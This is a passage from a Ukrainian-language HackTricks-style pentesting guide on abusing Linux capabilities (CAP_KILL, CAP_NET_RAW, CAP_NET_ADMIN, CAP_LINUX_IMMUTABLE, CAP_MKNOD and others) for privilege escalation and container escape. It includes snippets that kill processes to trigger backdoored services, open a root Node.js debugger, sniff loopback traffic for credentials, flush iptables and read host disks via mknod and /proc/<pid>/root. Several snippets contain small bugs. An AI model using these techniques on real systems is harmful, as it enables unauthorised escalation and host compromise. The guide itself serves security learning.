Не вгадуйте діапазон: читання деяких областей MMIO може мати побічні ефекти, а адреса, коректна на одній платформі, може керувати обладнанням або пам’яттю ядра на іншій. Для модифікації пам’яті ядра чи керування пристроями потрібне погоджене підтвердження, специфічне для платформи; безпечного універсального прикладу прямого запису не існує.

## CAP_KILL

**У випадках, визначених ядром, ця можливість обходить перевірки дозволів на надсилання сигналів процесам**.<sup>[[14]](#references)</sup>

**Приклад із виконуваним файлом**

Припустімо, що виконуваний файл **`python`** має цю можливість. Якщо ви могли б **також змінити конфігурацію якоїсь служби або сокета** (або будь-який файл конфігурації, пов’язаний зі службою), ви могли б додати туди бекдор, а потім завершити процес, пов’язаний із цією службою, і дочекатися виконання нового файла конфігурації з вашим бекдором.

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**Підвищення привілеїв за допомогою kill**

Якщо у вас є можливість використовувати kill і працює **програма Node.js від імені root** (або іншого користувача), ви, ймовірно, можете **надіслати** їй **сигнал SIGUSR1** , щоб вона **відкрила налагоджувач Node.js** , до якого можна під’єднатися.

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**Ця можливість дозволяє прив’язуватися до інтернет-портів із номером нижче 1024.** Вона не надає безпосередньо ширших можливостей для підвищення привілеїв.<sup>[[14]](#references)</sup>

**Приклад із виконуваним файлом**

Якщо **`python`** має цю можливість, він зможе прослуховувати будь-який порт і навіть підключатися з нього до будь-якого іншого порту (деякі служби вимагають підключень із привілейованих портів).

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html) дає процесам змогу **створювати RAW- і PACKET-сокети**, завдяки чому вони можуть формувати й надсилати довільні мережеві пакети. Це може створювати ризики для безпеки в контейнеризованих середовищах, зокрема підміну пакетів, впровадження трафіку й обхід засобів контролю мережевого доступу. Зловмисники можуть скористатися цим, щоб втручатися в маршрутизацію контейнерів або скомпрометувати безпеку мережі хоста, особливо за відсутності належного захисту брандмауером. Крім того, **CAP_NET_RAW** підтримує такі операції, як ping за допомогою RAW-запитів ICMP.<sup>[[14]](#references)</sup>

**Це може дозволити перехоплювати пакети за допомогою відповідного інтерфейсу сокетів.** Воно не надає безпосередньо ширших можливостей для підвищення привілеїв.<sup>[[14]](#references)</sup>

Щоб перевірити можливість викрадення облікових даних, також переконайтеся, що поточний обліковий запис може запускати інструмент перехоплення з ефективними можливостями, що потрібний трафік проходить через інтерфейс, видимий у його мережевому просторі імен, і що дані автентифікації передаються незашифрованими. Наприклад, облікові дані HTTP Basic, передані незашифрованим HTTP, можна перехопити на петльовому інтерфейсі, якщо інструмент перехоплення має до нього доступ. Перехід до іншого облікового запису також вимагає, щоб перехоплені облікові дані були дійсними для іншої особи; наявність файлової можливості чи видимого запиту входу сама по собі не доводить повторного використання пароля.

На бездротовому хості виконуваний інструмент аудиту WPS, наприклад `reaver` з дієвим `CAP_NET_RAW`, а також точка доступу й інтерфейс у режимі моніторингу, видимі через `iw dev`, є ще однією ознакою для перевірки. Це **не** доказ того, що ескалація привілеїв можлива: точка доступу має підтримувати автентифікацію за PIN-кодом WPS без дієвого блокування, бути доступною через бездротовий інтерфейс і розкривати PSK; привілеї хоста зміняться лише тоді, коли цей PSK повторно використовується для облікового запису. Пасивне перерахування має повідомляти про режими й можливості інтерфейсу, а не надсилати пробні запити чи перевіряти PIN-коди. Див. [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755) щодо вразливості PIN-коду WPS і [документацію проєкту Reaver](https://github.com/shift/reaver-wps) щодо поведінки інструмента.

**Приклад із бінарним файлом**

Якщо бінарний файл **`tcpdump`** має цю можливість, ви зможете використовувати його для перехоплення мережевої інформації.

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

Якщо **середовище** надає цю можливість, **`tcpdump`** також може використовувати її для перехоплення трафіку.<sup>[[14]](#references)</sup>

**Приклад із бінарним файлом 2**

У наведеному нижче прикладі використано код **`python2`** , який може бути корисним для перехоплення трафіку інтерфейсу «**lo**» (**локальний хост**). Код узято з лабораторної роботи «_Основи: CAP-NET_BIND + NET_RAW_» від [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com).<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html) надає власнику можливість **змінювати конфігурацію мережі**, зокрема налаштування брандмауера, таблиці маршрутизації, дозволи сокетів і параметри мережевого інтерфейсу в поточному мережевому просторі імен. Ця можливість також дає змогу ввімкнути на інтерфейсі цього простору імен нерозбірливий режим; це може відкрити трафік, що надходить на цей інтерфейс, але саме по собі не дозволяє перехоплювати довільний трафік на інтерфейсах в інших мережевих просторах імен.<sup>[[14]](#references)</sup>

Ці операції впливають на **поточний мережевий простір імен** процесу. Для керування мережевим станом хоста потрібен параметр `--network=host`, параметр Kubernetes `hostNetwork: true` або окремий механізм входу в простір імен. Сама по собі `CAP_NET_RAW` не надає універсального доступу до оболонки хоста, але вона була складовою задокументованого, специфічного для протоколу способу виходу: історичний ланцюжок GCE поєднував root, мережевий простір імен хоста, `CAP_NET_ADMIN`, `CAP_NET_RAW`, незашифрований трафік метаданих і запит агента гостьової системи, який можна було перехопити в гонці, щоб додати SSH-ключ. Повні передумови та застереження щодо сучасних метаданих HTTPS див. у матеріалі [GCP — вихід із Docker через мережу](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html).

**Приклад із бінарним файлом**

Припустімо, що **бінарний файл Python** має такі можливості.

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**Ця можливість дозволяє змінювати прапорці inode, наприклад незмінності та режиму лише дописування.** Вона не надає безпосередньо ширших можливостей для ескалації привілеїв.<sup>[[14]](#references)</sup>

**Приклад із бінарним файлом**

Якщо ви виявили, що файл має атрибут незмінності, а Python має цю можливість, ви можете **зняти атрибут незмінності й зробити файл доступним для змін:**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

Операції `FS_IOC_GETFLAGS` і `FS_IOC_SETFLAGS` зчитують і змінюють прапорці inode; `FS_IMMUTABLE_FL` — це прапорець незмінності, який знімає цей приклад.<sup>[[27]](#references)</sup>

> [!TIP]
> Зазвичай цей атрибут незмінності встановлюють і знімають за допомогою:
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) дає змогу виконувати системний виклик `chroot(2)`, за допомогою якого можна вийти з ненадійно налаштованого оточення `chroot(2)` відомими методами.<sup>[[11]](#references)[[14]](#references)</sup>

Це **можливість вийти з оточення chroot, а не самостійний спосіб втечі з контейнера на хост**. Вона не відкриває файлову систему хоста й не обходить її дозволи. Якщо кореневу файлову систему хоста вже змонтовано або вона доступна через `/proc/<pid>/root`, `chroot()` лише робить це наявне дерево кореневим каталогом процесу. Окремо, для зміни просторів імен монтування за допомогою `setns(2)` потрібні і `CAP_SYS_CHROOT`, і `CAP_SYS_ADMIN` у просторі імен користувача викликувача, а також `CAP_SYS_ADMIN` у просторі імен користувача, якому належить цільовий простір імен монтування.<sup>[[14]](#references)</sup>

- [Як вийти з різних варіантів оточення chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf).<sup>[[11]](#references)</sup>
- [chw00t: інструмент для виходу з chroot](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) дає змогу виконувати системний виклик `reboot(2)` для перезапуску системи, зокрема такі команди, як `LINUX_REBOOT_CMD_RESTART2`; він також дає змогу використовувати `kexec_load(2)` і, починаючи з Linux 3.17, `kexec_file_load(2)` для завантаження нових ядер або ядер аварійного відновлення з цифровим підписом відповідно.<sup>[[14]](#references)</sup>

У приватному просторі імен PID підтримуваний запит `reboot()` завершує роботу процесу init цього простору імен, а не перезавантажує хост. Отже, для перезавантаження хоста потрібен початковий простір імен PID, зазвичай доступний через спільний із хостом простір імен PID. Для захоплення системи через kexec також потрібні сумісний образ, доступний системний виклик і дозвільна політика блокування та підписів. Не виконуйте жодну з цих операцій на спільному хості лише для перевірки можливостей:

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html) було відокремлено від ширших повноважень **CAP_SYS_ADMIN** у Linux 2.6.37, щоб надати змогу використовувати виклик `syslog(2)`. Ця можливість дає змогу переглядати адреси ядра через `/proc` та подібні інтерфейси, коли параметр `kptr_restrict` має значення 1; він керує розкриттям адрес ядра. Починаючи з Linux 2.6.39, типовим значенням `kptr_restrict` є 0, тобто адреси ядра відкриті, хоча багато дистрибутивів із міркувань безпеки встановлюють значення 1 (приховувати адреси від усіх, крім uid 0) або 2 (завжди приховувати адреси).<sup>[[14]](#references)</sup>

Крім того, **CAP_SYSLOG** дає змогу отримувати доступ до виводу `dmesg`, коли для `dmesg_restrict` встановлено значення 1. Попри ці зміни, **CAP_SYS_ADMIN** зберігає можливість виконувати операції `syslog` через історичні причини.<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html) розширює можливості системного виклику `mknod`: крім звичайних файлів, FIFO (іменованих каналів) і сокетів домену UNIX, він дає змогу створювати спеціальні файли, зокрема:<sup>[[14]](#references)</sup>

- **S_IFCHR**: спеціальні символьні файли — пристрої, як-от термінали.
- **S_IFBLK**: спеціальні блокові файли — пристрої, як-от диски.

Ця можливість корисна процесам, яким потрібно створювати файли пристроїв, зокрема символьних або блокових.<sup>[[14]](#references)</sup>

Ця можливість входить до задокументованого набору типових можливостей Docker; перевіряйте фактичну конфігурацію середовища виконання, а не припускайте, що в кожному розгортанні використовуються однакові типові налаштування ([список типових можливостей Moby](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)).<sup>[[19]](#references)</sup>

Для втечі з контейнера `CAP_MKNOD` дає змогу створити відсутній вузол для реального пристрою хоста, але **не** створює сам пристрій і **не** обходить cgroup пристроїв. Для повного ланцюжка потрібні:

1. Ефективна можливість `CAP_MKNOD` у початковому просторі імен користувача, оскільки створення пристроїв не ізольоване просторами імен.
2. Правильний тип блочного пристрою або символьного пристрою, а також основний і додатковий номери реального пристрою хоста.
3. Дозвіл device-cgroup на відкриття цього пристрою.
4. Сумісний засіб читання з підтримкою файлових систем або `CAP_SYS_ADMIN` для монтування блочної файлової системи.
5. Дозволи файлової системи та LSM на створення й використання вузла.

Для лабораторного блочного пристрою сімейства ext, реальні основний і додатковий номери якого — `252:1`, перевірка лише для читання виглядає так:

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

Замініть номери на ті, які показує `/sys/class/block/<device>/dev`. Якщо вузол створюється, але під час відкриття повертається `Operation not permitted`, доступ і далі блокує device cgroup. Це звичайний результат у контейнері, який має лише стандартний Docker `CAP_MKNOD` без явного дозволу на пристрій.

Існує також окрема техніка **локального підвищення привілеїв із двома точками опори** , яку не слід плутати з прямим доступом до пристрою з контейнера. Процес root у контейнері, що спільно використовує початковий простір імен користувачів, може створити вузол блочного пристрою, а непривілейована оболонка на хості з відповідним UID відкриває цей вузол через `/proc/<container-pid>/root`. Тоді відкриття перевіряється в cgroup оболонки хоста, тож заборона доступу з боку device cgroup контейнера більше не захищає пристрій.<sup>[[7]](#references)</sup>

У контейнері створіть вузол і залиште запущеним процес із UID наявної точки опори на хості:

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

У наявній оболонці хоста з цим UID визначте PID контейнерного процесу, що перебуває в режимі очікування, і використайте його корінь procfs як шлях до пристрою:

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

Для цього ланцюжка потрібні обидві точки опори, простір імен користувачів зі зіставленням ідентифікаторів або спільний простір імен користувачів, дозвіл на перехід до цільового `/proc/<pid>/root`, реальний пристрій із правильними основним і додатковим номерами та зовнішня cgroup, що дозволяє відкриття. `hidepid`, правила доступу ptrace, LSM, несумісність файлової системи або переназначення простору імен користувачів можуть зірвати цю схему. Історична техніка цінна саме тим, що пояснює, як `/proc/<pid>/root` може обійти обмеження device cgroup *контейнера* ; це не означає, що одного лише `CAP_MKNOD` достатньо для виходу з контейнера зі звичайною ізоляцією.<sup>[[7]](#references)</sup>

### CAP_SETPCAP

У сучасних ядрах Linux із підтримкою файлових можливостей **`CAP_SETPCAP`** дає потоку змогу додавати можливості зі свого обмежувального набору до успадковуваного набору, вилучати можливості зі свого обмежувального набору та змінювати свої securebits. Ця можливість не дає процесу змоги довільно надавати можливості іншому процесу; така поведінка стосується лише ядер до версії 2.6.25 без підтримки файлових можливостей.<sup>[[14]](#references)</sup>

Системний виклик `capset()` може змінювати власні ефективний, дозволений та успадковуваний набори потоку, але новий дозволений набір не може містити можливостей поза наявним дозволеним набором, а зміни успадковуваного набору й надалі обмежені вимогами ядра.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [AttackDefense (Pentester Academy) — лабораторні вправи з підвищення привілеїв за допомогою можливостей Linux](https://attackdefense.pentesteracademy.com)
- [2] [Гримуар хакера — підвищення привілеїв у Linux](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Основи контейнерів Linux: можливості](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Можливості Linux: вступ](https://linux-audit.com/linux-capabilities-101/)
- [5] [Використання можливостей Linux](https://www.linuxjournal.com/article/5737)
- [6] [Надмірні можливості](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [Зловживання доступом до просторів імен монтування через /proc/pid/root](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Можливості Linux: навіщо вони існують і як працюють](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Розуміння можливостей у Linux](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [PoC для обходу seccomp, якщо дозволено ptrace](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [Як вибратися з різних варіантів chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c — оригінальний експлойт виходу з Docker із CAP_DAC_READ_SEARCH від Себастьяна Крамера](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) — сторінка посібника Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) — сторінка посібника Linux](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) — сторінка посібника Linux](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) — сторінка посібника Ubuntu](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) — сторінка посібника Linux](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [Запуск контейнерів — документація Docker](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) — сторінка посібника Linux](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) — сторінка посібника Linux](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) — сторінка посібника Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [містився всередині](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) — сторінка посібника Linux](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) — сторінка посібника Linux](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) — сторінка посібника Linux](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
